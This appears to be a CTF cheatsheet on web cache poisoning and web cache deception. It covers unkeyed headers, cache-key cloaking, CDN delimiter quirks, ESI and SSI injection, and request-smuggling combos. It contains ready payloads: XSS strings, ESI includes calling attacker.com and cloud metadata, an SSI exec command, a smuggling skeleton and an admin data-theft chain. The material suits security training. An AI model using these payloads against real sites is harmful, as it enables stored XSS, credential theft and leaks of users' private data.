# Cache Poisoning + Cache Deception — Hard CTF Web Cheatsheet

> Two siblings, opposite directions: **Cache Poisoning** = *you* put a malicious response in the cache so *victims* fetch it. **Cache Deception** = you trick the cache into storing the *victim's* private response so *you* can fetch it.
> CTF reality: hard cache challenges are won at the **cache-key** layer — what's keyed, what's unkeyed, where the parsers disagree. Optimize for that.

---

## 0. The CTF mental model (read this first)

Both bug classes have the same 4 walls:

1. **Cacheable wall** — is the response actually cached? (Cache-Control, age, X-Cache header, repeated request → identical timing).
2. **Discrepancy wall** — does the cache key match what the back-end uses to render? Where do the *cache normalizer* and the *app router* disagree?
3. **Trigger wall** — can *you* force a fresh cache miss to plant your variant, or does only a victim trigger that key?
4. **Impact wall** — what does landing in the cached body actually buy you? (Stored XSS, header-injection redirect, CSP-bypass, PII leak, auth-token theft, DoS).

Easy CTF = wall 4 obvious (XSS reflected → cache → done). Hard CTF = walls 2+3 stacked (custom CDN config, parameter cloaking, delimiter confusion, smuggling-assisted).

### Signals it's a cache challenge

- HTTP response headers: `X-Cache: HIT/MISS`, `Cf-Cache-Status`, `Age: <n>`, `Cache-Control: public, max-age=`, `X-Served-By`, `X-Cache-Hits`, `Via:` chain mentioning Varnish/Cloudflare/Akamai/Fastly/CloudFront, `Vary:`, `Surrogate-Control:`.
- Sending the same request twice returns instantly the second time (`Age` increments).
- A header you sent changes the **cached** body (others receive it).
- `/me`, `/profile`, `/account`, `/api/me` returns 200 to a *logged-out* visitor (deception oracle).
- "CDN cache hit ratio is 99%" — challenge description hints at cache layer.
- Two URLs that should serve the same content return slightly different (cache split occurred).
- Static-extension files (`.css`, `.js`, `.png`, `.svg`, `.woff`) are aggressively cached at edge.
- Challenge mentions Varnish/Fastly/Cloudflare/Akamai/Nginx-proxy_cache/Apache-mod_cache/Squid.

### Identification — what to look for in HTTP

| Header / fragment                              | Meaning                                   |
|-----------------------------------------------|-------------------------------------------|
| `X-Cache: HIT`/`MISS`/`STALE`                  | Generic                                   |
| `Cf-Cache-Status: HIT`                         | Cloudflare                                |
| `X-Cache: Hit from cloudfront`                 | CloudFront                                |
| `X-Served-By: cache-xxx`                       | Fastly                                    |
| `X-Cache-Hits: 2`                              | Fastly / Varnish                          |
| `Via: 1.1 varnish`                             | Varnish                                   |
| `X-Akamai-Transformed`, `X-Akamai-*`            | Akamai                                    |
| `Surrogate-Control: max-age=`                  | Fastly / Akamai                           |
| `Vary: ...`                                    | Adds headers to the cache key             |
| `Age: 42`                                      | Cached this many seconds ago              |
| `Cache-Control: public`                        | Cacheable                                 |
| `s-maxage=`                                    | Shared cache TTL (CDN-only)               |
| `stale-while-revalidate`                       | Stale serving permitted                   |
| `CDN-Loop: cloudflare`                         | CF                                        |
| `Server: nginx` + `X-Proxy-Cache: HIT`         | Nginx proxy_cache                         |
| `X-Drupal-Cache: HIT`                          | Drupal page cache                         |
| `X-WP-Super-Cache`                             | WP Super Cache                            |
| `X-Magento-Cache-Debug: HIT`                   | Magento Varnish                           |

---

# PART A — WEB CACHE POISONING (WCP)

---

## 1. Detection — universal probes

### 1.1 The cache-buster discipline (always)

Before any poisoning probe, append a *unique* random query param so you don't poison shared cache for everyone else during recon (and so you can verify your own poison):

```
?cb=$(date +%s)$RANDOM
?utm_x=poisoner1234
?_=1729453821
```

Burp Repeater → "Send to Param Miner" → cache-buster auto-included.

### 1.2 The "differential" oracle

Two requests to the same URL — if the **same** header injection in request A appears in the **response** of request B (no header), the cache stored your input. That's the win condition.

```
A: GET /home HTTP/1.1
   Host: target.com
   X-Forwarded-Host: evil.com?cb=42

B: GET /home HTTP/1.1
   Host: target.com
   ?cb=42

If response B contains 'evil.com' → poisoned.
```

### 1.3 First-shot probes (one per field)

```
GET /?cb=POISON1 HTTP/1.1
Host: target.com
X-Forwarded-Host: cb.attacker.com

GET /?cb=POISON2 HTTP/1.1
Host: target.com
X-Forwarded-Scheme: nothttps

GET /?cb=POISON3 HTTP/1.1
Host: target.com
X-Original-URL: /admin

GET /?cb=POISON4 HTTP/1.1
Host: target.com
X-HTTP-Method-Override: PUT

GET /?cb=POISON5 HTTP/1.1
Host: target.com
X-Forwarded-For: ' onerror=alert(1)//

GET /?cb=POISON6 HTTP/1.1
Host: target.com
Cookie: foo=' onerror=alert(1)//
```

For each: send → cache-buster off → resend without the header → see if injection persists.

### 1.4 Param Miner workflow

Burp Param Miner ("Guess headers" + "Guess cookies" + "Guess params"):

- Right-click request → Param Miner → "Guess headers" with cache-poisoning bucket.
- Watch for "*Identified header: X-Forwarded-Host (reflected in body)*".
- Repeat with "Guess parameters" — same idea for unkeyed query params.

Run Param Miner against every `cacheable` endpoint, then look at flagged inputs.

---

## 2. Cache fingerprint — which cache is in front?

Decision tree:

```
Response has Cf-Cache-Status / CF-Ray ?               → Cloudflare
Response has X-Cache: Hit from cloudfront ?           → CloudFront
Response has X-Served-By: cache-xxx / Fastly-Debug ?  → Fastly
Response has Via: 1.1 varnish ?                       → Varnish (any wrapper)
Response has X-Akamai-* / Akamai-Origin-Hop ?         → Akamai
Response has X-Proxy-Cache + Server: nginx ?          → Nginx proxy_cache
Response has Age: + Cache-Control + no above ?        → Generic / origin cache
Response has X-Drupal-Cache, X-WP-Super-Cache, etc ?  → App-level cache (poison via Vary)
```

Once you know the cache, you know:

- Its **default cache key** (URL path + query? lowercase host? scheme?).
- Which **headers it normalizes/strips** before forwarding.
- Whether `Vary` is honoured.
- Whether query string is part of the key (Cloudflare: no by default, must be enabled).
- What delimiters it considers path terminators.

### 2.1 Per-CDN cache-key default cheat

| CDN          | Default key                                | Quirks                                                       |
|--------------|--------------------------------------------|--------------------------------------------------------------|
| Cloudflare   | scheme + host + path  *(no query!)*         | Configurable; "Cache Everything" page rule changes a lot     |
| CloudFront   | host + path + selected query params         | Whitelisted forward-headers only                             |
| Fastly       | host + path + query  (configurable VCL)     | Honours `Surrogate-Key` purges                               |
| Akamai       | host + path + query  (URL "include params") | "Caching settings" UI controls forwarded headers              |
| Varnish      | host + path + query  (VCL default)          | Custom VCL can normalize or split arbitrarily                |
| Nginx        | `$scheme$proxy_host$request_uri`           | `proxy_cache_key` directive defines exactly                 |
| Apache       | URL only by default (`mod_cache`)          | `CacheKeyBaseURL` config knob                                 |
| Squid        | URL + Vary                                  | Strict RFC                                                   |

**The bug is almost always a discrepancy: the CDN keys on N components, the origin uses a different N+1 components to render.** Find the delta.

### 2.2 Quick header-strip test

Send these custom headers and check if they reach origin (echo via `/headers`-style endpoint or via an open-redirect):

```
X-Forwarded-Host: leak.attacker.com
X-Real-IP: 1.2.3.4
X-Originating-IP: 1.2.3.4
X-Forwarded-Scheme: foo
Forwarded: for=1.2.3.4;host=evil.com
```

If echoed → header reaches origin **and** isn't in cache key → poisoning candidate.

---

## 3. Cache key vs unkeyed inputs (the heart of WCP)

Anything not in the cache key but used by the origin = candidate.

### 3.1 Classic unkeyed inputs to probe

```
Host
X-Forwarded-Host
X-Forwarded-Scheme
X-Forwarded-Proto
X-Forwarded-Port
X-Forwarded-Server
X-Forwarded-For
X-Real-IP
X-Originating-IP
X-Original-URL
X-Rewrite-URL
X-Override-URL
X-HTTP-Method-Override
X-HTTP-Method
X-Method-Override
X-Host
X-Wap-Profile
True-Client-IP
CF-Connecting-IP
Fastly-Client-IP
X-Amz-Cf-Id
X-Akamai-Client-IP
X-User-Agent
User-Agent              (sometimes keyed via Vary, often NOT)
Accept-Language         (sometimes keyed)
Accept-Encoding
Cookie                  (rarely keyed in full — usually only Vary)
Referer
Origin
Via
Forwarded               (RFC 7239)
```

### 3.2 What lands where (typical origin behaviours)

| Header                       | Where origin uses it                              | Reflection target          |
|------------------------------|---------------------------------------------------|----------------------------|
| `X-Forwarded-Host`           | `<link rel="canonical">`, redirect, social meta   | HTML body                  |
| `X-Forwarded-Scheme`/`-Proto`| Builds absolute URLs in body                      | HTML body                  |
| `X-Forwarded-Port`           | URLs in body                                      | HTML body                  |
| `Host` (when CDN forwards)   | Same as `X-Forwarded-Host`                        | HTML body                  |
| `X-Original-URL`/`-Rewrite-URL`| Re-routes back-end to a different path           | Body replaced wholesale    |
| `X-HTTP-Method-Override`     | Lets GET become PUT/DELETE                         | Side effect (state change) |
| `User-Agent`                 | Mobile/desktop variant in body                     | Variant HTML               |
| `Accept-Language`            | Localized page                                     | Variant HTML               |
| `Cookie` (unkeyed)           | Personalized — DANGEROUS (leak via deception)      | Variant HTML               |
| `Referer`                    | "Back link", analytics, sometimes reflected        | HTML body                  |
| `Forwarded`                  | Like XFH                                           | HTML body                  |

### 3.3 Unkeyed query parameters

Modern CTF darling: Cloudflare's default cache key ignores query string entirely. If origin echoes `?utm_source=X` into the page and CDN serves that page from cache → poison with `?utm_source=<script>alert(1)</script>` then *the cache key is `/`*, so all visitors get your payload.

```
GET /?utm_source=" onerror=alert(1) x="
Host: target.com
```

CDN caches under key `https://target.com/`. Next visitor hits `/` → gets your XSS.

**Param Miner "Guess params"** finds these. The shorter the param name, the more likely it'll be unkeyed.

---

## 4. Unkeyed-header attack arsenal

### 4.1 X-Forwarded-Host (the classic)

```
GET /en/index.html?cb=1 HTTP/1.1
Host: target.com
X-Forwarded-Host: x"><script>alert(1)</script>

→ reflected into <link rel="canonical" href="//x"><script>alert(1)</script>">
→ cached at key /en/index.html  → all visitors XSS'd
```

Variants when `X-Forwarded-Host` is stripped:

```
X-Host: ...
X-Forwarded-Server: ...
X-Real-IP: ...               (sometimes echoed in body)
Forwarded: host=...
```

### 4.2 X-Forwarded-Scheme / X-Forwarded-Proto

```
X-Forwarded-Scheme: nothttps    → page builds URLs as nothttps://target.com/...
```

→ broken images / mixed-content / redirect to attacker scheme.

Combine: `X-Forwarded-Scheme: javascript` → some apps build `<a href="javascript://target.com">` → XSS on click.

### 4.3 X-Forwarded-Port

```
X-Forwarded-Port: 1\r\n   (CRLF injection — see §27)
X-Forwarded-Port: "><img src=x onerror=alert(1)>
```

### 4.4 X-Original-URL / X-Rewrite-URL (Symfony / Drupal / IIS)

Re-routes the back-end without changing the cache key:

```
GET /home HTTP/1.1
Host: target.com
X-Original-URL: /admin/users

CDN caches under key /home, origin returns /admin/users content.
```

Use this when you can plant an admin page into the cache of `/home`.

### 4.5 X-HTTP-Method-Override

State change via GET:

```
GET /api/users/1 HTTP/1.1
X-HTTP-Method-Override: DELETE
```

CDN caches a `200 OK` response for `/api/users/1`. Next visitor hits it = no effect (cache HIT). But the *state* changed. Useful for **CSRF via cache** in some chains.

### 4.6 Cookie poisoning

When `Vary` doesn't include `Cookie` but origin uses one to render:

```
Cookie: lang=en-"><script>alert(1)</script>
```

If `lang` cookie is used to build `<html lang="en-...">`, the response includes your payload. Cache stores it. Next visitor (different cookie) gets your `<script>`.

### 4.7 Referer

```
Referer: "><script>alert(1)</script>
```

Some apps embed a "Back to <previous>" link with Referer reflected.

### 4.8 Authorization / Origin headers

When `Origin` is reflected (CORS preflight):

```
Origin: https://evil.com
```

If `Access-Control-Allow-Origin: https://evil.com` lands in the cache, the CDN serves CORS-permissive headers to everyone.

### 4.9 CRLF in header → split response → poison

```
X-Forwarded-Host: evil.com%0d%0aSet-Cookie:%20admin=1
X-Forwarded-Host: evil.com%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0a...
```

When CDN-or-origin echoes CRLF, you can split the response and inject a fully separate cached response. Cloudflare/Akamai strip raw CRLF; sometimes URL-encoded forms slip in.

---

## 5. Unkeyed cookie attacks

If `Vary: Cookie` is absent, but Cookies feed rendering, every visitor receives the cached variant for **whoever's cookie was used to render**.

**Cache-cookie split bug** (modern CTF favourite):

```
GET / HTTP/1.1
Host: target.com
Cookie: session=mine; lang=en-"><script>alert(1)</script>
```

Response includes XSS, cached. Next visitor with `lang=fr` cookie gets your `en-"><script>` page because the cache key didn't include `lang`.

**Cache-cookie poisoning via fat cookie:**

Origin only honours first `lang=`; cache de-dupes; difference in order = different keys.

---

## 6. Cache key normalization / cloaking

This is the **modern WCP gold**. James Kettle's "Web Cache Entanglement".

The cache normalizes the URL/query before keying; the origin uses raw. Discrepancies = poisoning.

### 6.1 Trailing-slash normalization

| URL                | Cache key      | Origin     |
|--------------------|----------------|------------|
| `/page`            | `/page`        | `/page`    |
| `/page/`           | `/page/`       | `/page`    |
| `/page;a=b`        | `/page`        | `/page` with `;a=b` matrix param |
| `/page%2f`         | `/page%2f`     | `/page`     |
| `/page#x`          | `/page`        | `/page`     |

Send to `/page;<poison>` — cache keys `/page`, origin processes matrix param.

### 6.2 Cache-key cloaking via duplicate query params (HPP)

```
GET /?utm_source=normal&utm_source=<script>alert(1)</script>
```

- Cache parses first `utm_source` = `normal` → caches under that key.
- Origin reads last `utm_source` = XSS → reflects it.
- Cache stores XSS under "innocent" key.

Reverse the order to attack different parsers.

### 6.3 Cache-key cloaking via fragment / pseudo-fragment

```
GET /search?q=normal%23<script>alert(1)</script>
```

- Cache treats `%23` as part of the path → keys differently.
- Origin URL-decodes → fragment ignored → `q=normal` cached as `q=normal#...`.

Depends on cache decoder.

### 6.4 Cache-key cloaking via encoding

```
%2e %2f %3f %23 %20 %09 %00
double-encoded: %25 followed by hex
```

If CDN decodes `%2f` but origin doesn't (or vice versa), key vs path mismatch.

### 6.5 Case sensitivity

Some caches lowercase paths/hosts; origins are case-sensitive (Linux). `/Index.html` vs `/index.html` may key as same on Cloudflare but be different files on origin (rare).

### 6.6 Vary-header poisoning (split)

If origin sets `Vary: User-Agent`, CDN keys per UA. Send a malicious UA that origin treats specially → cache splits.

### 6.7 Cache-Control / Pragma override

Add `Pragma: no-cache` from your request → origin may set `Cache-Control: public, max-age=3600` anyway (modern CDNs ignore client Pragma).

---

## 7. HTTP parameter cloaking (HPP for cache)

Different parsers, same request:

| Parser           | Reads first | Reads last | Concatenates |
|------------------|-------------|------------|--------------|
| ASP.NET          | concat (,)  |            |              |
| ASP              |             |            | concat       |
| PHP              |             | last       |              |
| Tomcat / Java    |             | last       |              |
| Express          |             | last       | array        |
| Flask            | first       |            |              |
| Ruby on Rails    |             | last       |              |
| Cloudflare cache | first       |            |              |
| Nginx (default)  | first       |            |              |
| Varnish          | depends VCL |            |              |

So `?id=1&id=2` keys at Cloudflare under `id=1`, hits Express which sees `id=2`.

### 7.1 Cache split by HPP

```
GET /search?q=normal&q=<script>alert(1)</script>
Host: target.com
Cf-Connecting-IP: 1.2.3.4
```

CF cache: `q=normal`. Origin: `q=<XSS>`. Cached XSS under benign key.

### 7.2 Array param injection

```
?user[id]=1&user[role]=admin
```

If app & CDN parse `[ ]` differently → mass-assignment + cache split.

---

## 8. Encoded character cloaking

Common decoder discrepancies (test all):

```
%00 (NULL)          → some caches stop, origin trims
%0a / %0d (CRLF)    → header injection
%09 (TAB)           → URL whitespace
%20 (space)         → most key normalize
%23 (#)             → cache may keep, origin treats as fragment
%2e (.) / %2f (/)   → path traversal vs key opacity
%3b (;) / %2c (,)   → matrix params
%5c (\)             → Windows path; sometimes origin treats as /
%85 (NEL) / %a0 (NBSP) → URL whitespace per WHATWG vs RFC
```

Mix lowercase/uppercase hex: `%2F` vs `%2f` — some caches dedupe, some don't.

Double-encode: `%252e%252e%252f` vs `%2e%2e%2f`.

---

## 9. Cache splitting (force a miss you can poison)

You want your poisoned variant to be **the** cached version. Sometimes you must:

- Wait for cache expiry (`Age` near `max-age`).
- Force MISS via cache-buster + then plant your variant under the canonical key.
- Trigger purge via API/UI (only if CTF gives you that surface).
- Race: simultaneously send N requests, hoping yours wins the SET.

### 9.1 The "cache buster" workflow for poisoning

1. Pick the canonical URL: `/products?cb=` — leave cb empty/normal.
2. Send your poison with `?cb=normalvalue` first to confirm reflection.
3. Drop `?cb=` and send the *bare* canonical URL with the poison header → cache writes under canonical key.
4. Verify with a clean browser/curl: bare canonical now returns poisoned body.

---

## 10. Stored DOM XSS via cache

Reflected XSS in an unkeyed header = "throwaway". Cached version = stored XSS for everyone hitting the URL until TTL.

Maximize impact:

- Target highly-cached pages (homepage, login, 404, error pages).
- Pick payloads that bypass CSP — usually `<script src>` from a CSP-whitelisted CDN (jsdelivr, cdnjs, google-analytics).
- Cookie + Authorization stealing via `fetch('/api/me')` then exfil.

---

## 11. Stored cookie / config / state poisoning

When the poisoned response includes `Set-Cookie:` headers, *every* visitor receives the cookie. Chain:

- Inject `Set-Cookie: session=attacker-session` → session fixation on cached page → ATO on submission.
- Inject `Set-Cookie: lang=fr-"><script...` → triggers later reflection.

---

## 12. ESI (Edge Side Includes) injection ⭐⭐

If the cache supports ESI (Varnish, Akamai, Squid w/ mod_esi), `<esi:include>` directives in cached responses are resolved at edge.

```html
<esi:include src="http://attacker.com/" />
<esi:include src="/admin/users" />        <!-- SSRF to internal -->
<esi:vars>$(HTTP_COOKIE)</esi:vars>        <!-- cookie leak -->
<esi:vars>$(QUERY_STRING)</esi:vars>
```

Detect:

- Some Varnish setups send `Surrogate-Capability: server="ESI/1.0"`.
- Inject `<esi:vars>$(HTTP_HOST)</esi:vars>` → look for `target.com` in body.

Akamai's ESI extension supports `<esi:debug/>` — full debug dump.

### 12.1 ESI → SSRF → flag

```
<esi:include src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/>
<esi:include src="file:///etc/passwd"/>    <!-- some implementations -->
```

### 12.2 ESI → XSS

`<esi:include src="...">` of an attacker page that returns a `<script>` → executes in target origin.

---

## 13. Static-content fallback poison

Apps often serve a static fallback (index.html) for unknown paths, **cached aggressively** as if static. Inject via path parsing differences:

```
/foo.css       → 404 routed to index.html with "foo.css not found" reflected
/foo.css/      → cache stores .css extension (long TTL)
```

Combine with reflection in 404 body → long-lived poisoned 404.

---

## 14. Cache poisoning chains

| Chain                                                | Result                              |
|------------------------------------------------------|-------------------------------------|
| WCP + reflected XSS                                  | Stored XSS on home page             |
| WCP + open redirect                                  | Targeted phishing via cached page   |
| WCP + CSP whitelist gadget                           | Bypass strict CSP                   |
| WCP + Set-Cookie injection                           | Session fixation → ATO              |
| WCP + cache 404                                      | Long-lived stored XSS               |
| WCP + ESI                                            | SSRF / RCE at edge                  |
| WCP + DoS payload (`/?cb=` huge response cached)     | App-wide DoS                        |
| HTTP request smuggling + WCP                         | Poison any cacheable URL           |
| WCP + WCD                                            | Steal *and* poison in one flow      |

---

# PART B — WEB CACHE DECEPTION (WCD)

---

## 15. The mental model

WCD = trick the cache into believing the *victim's* dynamic page is static (e.g. CSS), so it stores the personalized response → attacker fetches the static-looking URL → reads victim PII / tokens.

Two ingredients:

1. **Path-confusion**: append a fake static extension to a dynamic path. Origin returns the dynamic body (e.g. `/account`'s HTML); cache sees `.css` → stores.
2. **Trigger**: get the victim's browser to visit `/account/anything.css` while authenticated.

### Signals it's a WCD challenge

- Pages like `/me`, `/account`, `/profile`, `/dashboard`, `/api/me`, `/settings` return personalized HTML/JSON.
- Static-extension URL routes pass through unchanged (`/account/x.css` → app renders `/account`'s view).
- CDN aggressively caches `*.css`, `*.js`, `*.png`, `*.woff`, `*.ico`, `*.svg`, `*.map`, `*.json` (sometimes).
- Two visits to `/me/anything.css` (one anon, one logged-in) return the same body → cached.

---

## 16. Identification — the WCD oracle

### 16.1 The classic test

1. **You (logged in)** visit `/me/x.css` → server returns your `/me` content (dashboard HTML with email/name).
2. **You (logged out, or attacker in another browser)** visit the same `/me/x.css` → if you get the *logged-in user's* HTML, the cache served it.

To self-test without a victim:

1. Log in as user A.
2. `curl https://target.com/me/x.css?cb=1` — observe response (your dashboard).
3. Log out.
4. `curl https://target.com/me/x.css?cb=1` (same cb!) — if same dashboard returns, cache HIT → WCD confirmed.

### 16.2 X-Cache HIT/MISS oracle

Visit twice → second has `Age: 1` and `X-Cache: HIT` → cached.

### 16.3 Vary-header trap

If origin sets `Vary: Cookie` correctly, deception fails (each cookie gets a separate cache entry). Most CTF WCD bugs = origin forgot to set Vary or CDN ignores it.

---

## 17. Classic /me.css path confusion ⭐⭐⭐

The original (Omer Gil, 2017): `https://target.com/account.css`.

Variants:

```
/me/x.css
/me.css
/me/anything.png
/account/random.js
/api/me?cb=1.css
/api/me/foo.json
/profile/anything.woff
/settings/anything.svg
/dashboard/x.css
/admin/anything.css
/billing/x.css
/orders/recent/x.css
```

Any handler that ignores the trailing `/...` and falls back to the parent route is vulnerable.

---

## 18. CDN-specific path normalization quirks

This is where modern WCD lives — different caches treat path delimiters differently. Find the delimiter your CDN treats as "static-extension" but origin treats as part of the route.

### 18.1 Cloudflare

- Caches by full path + (configured) query.
- `;` treated as part of path → `/me;.css` keys differently than `/me.css`.
- `%2f` decoded then keyed → `/me%2fx.css` may key as `/me/x.css`.

### 18.2 Akamai

- Famous for **delimiter-confusion**: Akamai treats `;`, `,`, ` `, `\t`, and even unusual chars as path terminators for cache-key purposes.
- `/me;x.css` may be keyed as `/me`, origin routes as `/me;x.css`.

### 18.3 Fastly

- VCL-defined. Default: full path.
- `/me/x.css` is the standard hit.

### 18.4 CloudFront

- Caches by path + whitelisted query params.
- `/me/x.css` standard.
- Lambda@Edge may rewrite — read source.

### 18.5 Nginx / Apache (origin caches)

- `proxy_cache_key` defines exactly. If `$uri` (decoded), `%2f`/`%2e` matter.

### 18.6 The "delimiter confusion" table (2024 research)

Try every delimiter between path and fake extension:

```
/me/x.css           classic slash
/me;x.css           semicolon — Akamai
/me.x.css           dot
/me%2fx.css         encoded slash
/me%00x.css         NULL
/me%0ax.css         LF
/me%0dx.css         CR
/me%09x.css         TAB
/me%20x.css         SPACE
/me?x=y.css         query trick (cache key includes? maybe not)
/me#x.css           fragment (cache ignores)
/me!x.css
/me$x.css
/me,x.css           comma
/me:x.css
/me@x.css
/me\x.css           backslash
/me|x.css
/me*x.css
/me(x.css
/me)x.css
/me[x.css
/me]x.css
/me{x.css
/me}x.css
/me%2ex.css         encoded dot
/me/./x.css         path traversal
/me/..%2f.css       traversal
/me%252fx.css       double-encoded slash
/me/x.png%3fx       fake query inside extension
```

Pair every delimiter × every static extension (`.css .js .png .svg .woff .woff2 .ico .map .json`).

---

## 19. Modern WCD (path-parameter / matrix delimiter confusion)

PortSwigger's "Gotta cache 'em all" (2024) research expanded WCD:

- **Path parameter** smuggling: `/me;foo=bar/x.css`.
- **Trailing-bytes** confusion: `/me%2f.css` (encoded slash followed by .css).
- **Backslash on Windows**: `/me\x.css` may be `/me\x.css` to origin (Linux) but `/me` to cache.
- **`#` not actually a fragment**: some non-browser caches keep `#` in path.
- **Double-question-mark**: `/me??cb=1`.

### 19.1 Headers + path confusion

Pair WCD with header injection:

```
GET /me/x.css HTTP/1.1
Host: target.com
X-Original-URL: /admin/users
```

→ cache keys `/me/x.css` (static-looking), origin routes to `/admin/users`. **Admin page cached at static URL.**

### 19.2 PII targets

What's worth stealing via WCD:

- `/me`, `/api/me`, `/account` → email, name, tokens.
- `/api/users/<id>/token` → API tokens.
- `/csrf-token`, `/auth/refresh` → CSRF / refresh tokens.
- `/api/billing` → cards (PCI), addresses.
- `/api/messages` → DMs.
- `/api/orders` → order history.
- `/api/2fa/secret` → TOTP seed (rare but real).
- GraphQL `/graphql` POST→GET conversion + WCD = full personalized doc cached.

---

## 20. Auth-context deception

For WCD to land, the victim's authenticated response must be the one cached. So:

1. Trigger an authenticated request to `/me/x.css` (you'll do this yourself if you have an account; in CTF the "victim" is often the admin bot).
2. Make sure that response is `Cache-Control: public` *or* the CDN ignores no-store.
3. Refetch as anonymous → read.

**Forcing the bot:** if the challenge gives you an "Admin will visit your URL" button:

```
<img src="https://target.com/me/x.css?cb=$RANDOM">
```

The bot loads your URL → makes a same-origin request to `/me/x.css` (authenticated as admin) → CDN caches admin's `/me` content under `/me/x.css`.

Then you fetch `https://target.com/me/x.css?cb=$SAME` to retrieve.

---

## 21. PII exfil chain (full)

```
1. Recon: confirm /me reflects user data.
2. Confirm /me/x.css returns same body (path routing).
3. Confirm cache stores .css (X-Cache: HIT on 2nd request).
4. Pick unique cb so admin's response is the one cached.
5. Send bot to /me/x.css?cb=42 while authenticated.
6. You fetch /me/x.css?cb=42 → admin's PII.
```

---

# PART C — Cache-adjacent

---

## 22. HTTP request smuggling → cache poisoning ⭐⭐⭐

Smuggling lets you prefix a *second* request that the back-end will process. Pair with cacheable URLs to poison **any** cached URL even without an unkeyed header.

### 22.1 CL.TE / TE.CL primer

- Front-end uses `Content-Length`; back-end uses `Transfer-Encoding`. Or vice versa.
- Smuggled prefix can be: `GET /poisoned HTTP/1.1\r\nHost: target.com\r\nX-Forwarded-Host: evil.com\r\n\r\n`.
- Next *legit* request from anyone gets concatenated. Their `GET /poisoned` arrives with `X-Forwarded-Host: evil.com` → cached.

### 22.2 H2.CL / H2.TE downgrade smuggling

HTTP/2 → HTTP/1.1 downgrade between CDN and origin → smuggling vector survives even on hardened TE/CL servers (PortSwigger's "HTTP/2: The Sequel is Always Worse").

### 22.3 Cache-poisoning-via-smuggling skeleton

```
POST /api HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
0

GET /home HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

```

Front-end processes one request; back-end processes two. Cache stores `/home` poisoned for the next victim that requests it.

### 22.4 Smuggle-cache combo wins

| Combo                                | Result                           |
|--------------------------------------|----------------------------------|
| Smuggle + WCP unkeyed header         | Poison *any* page                |
| Smuggle + WCD                        | Steal admin response of *any* path|
| Smuggle + CDN auth-bypass            | Bypass paywall / gate            |
| Smuggle + CRLF response split        | Inject Set-Cookie globally       |

See your dedicated smuggling cheatsheet for full TE/CL/H2 chains.

---

## 23. HTTP/2 downgrade cache poisoning

HTTP/2 forbids many CRLF-related bugs in headers, but if CDN→origin is HTTP/1.1, the downgrade reintroduces them.

Inject CRLF via h2 pseudo-header `:path` or via a single h2 header value containing `\r\n`:

```
:path: /home HTTP/1.1\r\nHost: evil.com\r\n\r\nGET / HTTP/1.1\r\nHost: target.com
```

(CDN encodes as h1 request — splits into two requests for origin.)

---

## 24. Range request cache poisoning

Servers handle `Range: bytes=0-N` by returning `206 Partial Content`. Some caches store the partial response *as if it were full*. Subsequent visitors get a truncated body.

```
GET /script.js HTTP/1.1
Range: bytes=0-100
```

If cache stores truncated body → script breaks → DoS, or worse, alters semantics.

For *poisoning*, find a route that builds the response body based on `Range` header → cached.

---

## 25. SSI (Server-Side Includes) injection ⭐

Older Apache / Nginx with SSI enabled — `<!--#exec cmd="id"-->` in a cached body executes at next render.

Detect: file extension `.shtml`. Or `Server: Apache` with `Options +Includes`.

```
<!--#echo var="DOCUMENT_NAME" -->
<!--#exec cmd="id" -->
<!--#include virtual="/etc/passwd" -->
```

Pair with WCP — inject SSI directives via unkeyed header into a cached `.shtml` page.

---

## 26. Vary header confusion

`Vary` tells the cache to add headers to the key. Bugs:

- Origin sets `Vary: User-Agent` *after* CDN has already cached without that header → all UAs get same response.
- Origin sets `Vary: Origin` for CORS, but cache doesn't honour `Vary` → CORS bypass.
- App sets `Vary` based on a header **the client can suppress** → cache split bypass.

Test:

```
GET / HTTP/1.1
Host: target.com
(no User-Agent)
```

If response varies vs with UA, but cache doesn't split → cached UA-specific content served cross-UA.

---

## 27. Cache-key CRLF injection

CDNs that decode the URL path and stop at CRLF can be tricked:

```
GET /home%0d%0a HTTP/1.1
```

Cache keys `/home%0d%0a` (literal) but origin treats as `/home` + trailing CRLF. Two requests, different cache keys, same response → cache splitting (helpful for poisoning a fresh key you control).

---

## 28. CDN auth bypass via cache

When CDN caches `/admin` 401 response, then admin logs in and CDN caches `/admin` 200 → next anon visitor gets the cached 200 (with admin's body). This is essentially WCD with auth at the door.

Also: `Cache-Control: private` is often ignored by aggressive CDNs configured "Cache Everything".

---

# PART D — Shared

---

## 29. Recent hard-CTF cache archetypes (2023–2026)

What "hard cache" actually looks like in modern HTB/PicoCTF/DiceCTF/SekaiCTF/N1CTF/0CTF/RealWorldCTF events:

1. **Unkeyed `X-Forwarded-Host` poisoning the home page** behind Cloudflare with "Cache Everything" page rule → stored XSS via canonical link. Classic.
2. **Param Miner gadget**: unkeyed `?id=` reflected into `<title>` → unkeyed query → cache poison via Cloudflare's "query-not-in-key" default.
3. **Cookie poisoning where `Vary: Cookie` was forgotten**: `lang` cookie reflected → cached for all visitors.
4. **Akamai delimiter WCD**: `/me;x.css` lands as `/me` at origin, `/me;x.css` at cache → steal admin profile.
5. **CloudFront `index.html` fallback caching**: `/admin/x.css` 404s but body echoes path → cached XSS at static URL.
6. **Smuggling + WCP**: TE.CL smuggle prefixes `X-Forwarded-Host: evil.com` to next victim's `/home` request → cached.
7. **HTTP/2 downgrade smuggle → cache poison** behind ALB → back-end Spring.
8. **ESI injection in Varnish**: `Surrogate-Capability` exposed, inject `<esi:include src="http://169.254.169.254/...">` to leak IMDS via cached body.
9. **GraphQL POST→GET conversion + WCD**: `?query=...` GET cached, victim's authenticated GraphQL response leaked.
10. **Cache deception on `/api/me` with `Accept` header trick**: `Accept: text/css` triggers fallback CSS view but body remains JSON → cache stores under .css key.
11. **Set-Cookie injection via CRLF in header** → globally cached `Set-Cookie: session=fixed`.
12. **NGINX `merge_slashes off` + WCD**: `/me//x.css` keyed differently than `/me/x.css`.
13. **Cloudflare Workers script that re-routes based on header** (custom unkeyed) → WCP.
14. **OAuth callback cached** because the `state` param is unkeyed at CDN → next victim hijacks.
15. **Static-asset cache + PHP file extension trick**: `/profile.php/x.css` runs PHP, returns dashboard, cached at .css.
16. **`Cache-Control: no-store` ignored by Varnish "abandon"** → personalized page leaked.
17. **`Vary: User-Agent` cache split** but UA is normalised to "Mobile/Desktop" by origin → only 2 buckets, easy collision.
18. **HTTP request line whitespace tricks**: `GET  /admin HTTP/1.1` (double space) — cache vs origin disagreement.
19. **WP Super Cache / Drupal page cache** poison via `User-Agent` reflection.
